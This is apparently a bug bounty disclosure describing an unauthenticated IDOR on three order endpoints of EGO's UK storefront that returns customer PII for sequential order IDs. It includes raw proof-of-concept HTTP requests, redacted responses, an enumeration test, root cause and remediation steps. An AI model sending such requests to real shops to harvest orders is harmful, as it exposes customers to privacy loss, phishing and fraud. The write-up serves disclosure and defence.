---
title: "EGO: Unauthenticated IDOR on Order Endpoints Exposes PII for Any Order"
date: 2026-12-08 00:00:00 +0000
categories: [Web, IDOR]
tags: [bugbounty, api, broken-access-control, idor, pii, fixed]
---
 
Three order-related endpoints on EGO's commerce middleware accept nothing but a sequential order ID and no authentication, returning full customer PII and, for one of them, the complete BigCommerce admin order object.
 
## Target
 
`ego.co.uk`: the UK e-commerce storefront for [EGO Power+](https://egopowerplus.co.uk), an outdoor power equipment brand (cordless mowers, chainsaws, hedge trimmers, leaf blowers) owned by Chervon.

![texto alternativo](/assets/img/posts/Screenshot%202026-12-07%20151331.png)

## Summary
 
Three order-middleware endpoints share the same missing check: none of them verify that the caller owns, or is otherwise authorized to view, the order ID supplied.
 
1. `POST /api/commerce/custom/getOrderInfo` returns billing/shipping address, name, phone, `customerId`, `cartId`, IP address, line items, payment method and totals for any order ID, with no authentication.

![texto alternativo](/assets/img/posts/Screenshot%202026-12-08%20011514.png)

2. `POST /api/commerce/custom/getOrder` returns the full **BigCommerce Admin API v2** order object for any order ID, including `billing_address.email`, `ip_address`, `payment_method`, `store_credit_amount`, `staff_notes` and `payment_status`.

![texto alternativo](/assets/img/posts/Screenshot%202026-12-08%20011428.png)

3. `POST /api/commerce/custom/getOrderCoupons` accepts any order ID with no authentication, and would return coupon codes for orders that have any attached.

![texto alternativo](/assets/img/posts/Screenshot%202026-12-08%20011628.png)
 
Order IDs are numeric and sequential, so an attacker can walk the ID space and pull every order ever placed, including guest checkouts. The `/order-confirmation?orderNumber=<id>` page performs its ownership check **client-side** after already calling `getOrderInfo`; calling the API directly skips that check entirely.
 
**Why this is a bug and not by-design:** these endpoints exist to let the confirmation page show a customer their own just-placed order. Nothing about that use case requires the server to hand back someone else's order when asked.
 
## Background
 
`getOrderInfo` and `getOrder` back the order-confirmation page a customer sees right after checkout, a legitimate need, since the customer has to be able to view what they just bought. `getOrderCoupons` exists to show which discount codes applied to an order. All three are reasonable endpoints for a logged-in or just-completed-checkout customer to call about *their own* order.
 
The problem starts the moment you call them about someone else's.
 
## Proof of Concept
 
### Step 1: Pull an order with no authentication
 
```http
POST /api/commerce/custom/getOrderInfo HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
Origin: https://ego.co.uk
Referer: https://ego.co.uk/order-confirmation?orderNumber=<order_id>
 
{"id":"<order_id>"}
```
 
Response (200, from a disposable test order):
 
```json
{
  "billingAddress": {
    "address1": "<address>",
    "city": "<city>",
    "country": "United Kingdom",
    "firstName": "<first_name>",
    "lastName": "<last_name>",
    "phoneNumber": "<phone>",
    "postalCode": "<postcode>",
    "state": "<state>"
  },
  "id": "<order_id>",
  "lineItems": [
    {
      "id": "<line_item_id>",
      "productId": "40181",
      "productName": "Gift Card",
      "quantity": 1,
      "sku": "GIFT-CARD",
      "totalPrice": {"amount": 100, "currency": "GBP"},
      "unitPrice": {"amount": 100, "currency": "GBP"}
    }
  ],
  "orderDate": "2026-12-07T10:06:20.000Z",
  "paymentMethod": "storecredit",
  "shippingAddress": { "...": "same shape as billingAddress" },
  "status": "Completed",
  "totalPrice": {"amount": 0, "currency": "GBP"},
  "customerId": "<customer_id>",
  "cartId": "<cart_id>",
  "ipAddress": "<ip_address>",
  "channelId": 1536489,
  "isVirtualOnly": true,
  "storeCreditAmount": 100
}
```
 
No cookie, session or auth header of any kind was sent with this request — the ID alone is sufficient.
 
### Step 2: Pull the full BigCommerce admin object
 
```http
POST /api/commerce/custom/getOrder HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
Origin: https://ego.co.uk
Referer: https://ego.co.uk/order-confirmation?orderNumber=<order_id>
 
{"id":"<order_id>"}
```
 
Response (200, trimmed):
 
```json
{
  "id": "<order_id>",
  "customer_id": "<customer_id>",
  "status": "Completed",
  "payment_method": "storecredit",
  "payment_status": "paid",
  "store_credit_amount": "100.0000",
  "ip_address": "<ip_address>",
  "geoip_country": "United States",
  "currency_code": "GBP",
  "staff_notes": "",
  "customer_message": "",
  "cart_id": "<cart_id>",
  "billing_address": {
    "first_name": "<first_name>",
    "last_name": "<last_name>",
    "street_1": "<address>",
    "city": "<city>",
    "zip": "<postcode>",
    "country": "United Kingdom",
    "phone": "<phone>",
    "email": "<test_account_email>"
  },
  "products": [
    {
      "id": "<line_item_id>",
      "order_id": "<order_id>",
      "product_id": 40181,
      "name": "Gift Card",
      "sku": "GIFT-CARD",
      "quantity": 1
    }
  ]
}
```
 
This is BigCommerce's internal Admin API v2 order object, surfaced on an unauthenticated public endpoint — including fields like `staff_notes` and `ip_address` that a customer-facing confirmation page has no reason to expose even to the order's rightful owner.
 
### Step 3: Cross-account enumeration (metadata only, no PII retained)
 
Order IDs are dense and sequential. Requesting a handful of adjacent IDs with no cookies, and recording only `id`, `customerId`, `status` and line-item count (no names, addresses or other PII), confirmed the pattern holds across unrelated accounts:
 
```text
<order_id_2>  customerId=<redacted>  Awaiting Fulfillment  billing=true  lineItems=2
<order_id_3>  customerId=<redacted>  Awaiting Fulfillment  billing=true  lineItems=2
<order_id_4>  customerId=<redacted>  Awaiting Fulfillment  billing=true  lineItems=2
<order_id_5>  customerId=<redacted>  Awaiting Fulfillment  billing=true  lineItems=4
```
 
Every ID returned `200` with a full billing address and line items, including orders placed as a guest (`customerId=0`). Across the small range sampled, order IDs were dense enough that essentially every ID in between was a real order — meaning a script walking the ID space would recover a large fraction of all orders ever placed, not just a few scattered hits.
 
### Step 4: getOrderCoupons
 
```http
POST /api/commerce/custom/getOrderCoupons HTTP/1.1
Host: ego.co.uk
Content-Type: application/json
 
{"id":"<order_id>"}
```
 
Returned an empty `200` for an order with no coupons applied. The endpoint accepts any order ID with no authentication; an order that did have coupons attached would return those codes to anyone who asked.
 
## Root Cause
 
- The middleware exposes BigCommerce Admin API operations (`getOrder`, `getOrderInfo`) without checking session or ownership server-side.
- The actual `customerId`/`cart_id` ownership check lives in the `order-confirmation` page's client-side JavaScript, not on the server — so calling the API directly bypasses it completely.
- `getOrder` returns the full admin object rather than a scoped customer-facing DTO, leaking internal fields (`staff_notes`, `ip_address`, `billing_address.email`) that have no reason to reach a public endpoint at all.
 
## Impact
 
- **Mass PII exposure:** full name, address, city, postcode, country, phone, email, IP address and order contents for any customer, including guest checkouts (`customerId=0`).
- **Trivial enumeration:** sequential numeric IDs mean a simple script can walk the range and harvest historical and new orders alike.
- **Phishing and fraud enablement:** enough real data (name, address, real order number) to credibly impersonate EGO in scam emails or texts referencing a customer's actual order.
- **Additional sensitive fields:** payment method, store-credit balance, gift-card amounts, recipient emails on line items, and internal `staff_notes` via `getOrder`.
- **Compliance exposure:** personal data of UK customers exposed at scale (UK GDPR), with a plausible breach-notification obligation if unauthorized access is confirmed to have occurred in the wild.
 
## Remediation
 
1. Require authentication on `getOrderInfo`, `getOrder` and `getOrderCoupons`.
2. Authorize server-side: the session's `customerId` must match the order's `customerId`. For guest orders, require a non-guessable order token or an email + cart-token pair instead of the bare numeric ID.
3. Remove the full BigCommerce admin object (`getOrder`) from the public middleware, or replace it with a minimal DTO that drops `staff_notes`, `ip_address`, `billing_address.email` and other internal fields.
4. Add rate limiting and ID-enumeration detection on all three endpoints.
5. Audit access logs for the affected endpoints and notify under UK GDPR if unauthorized access is confirmed to have occurred.
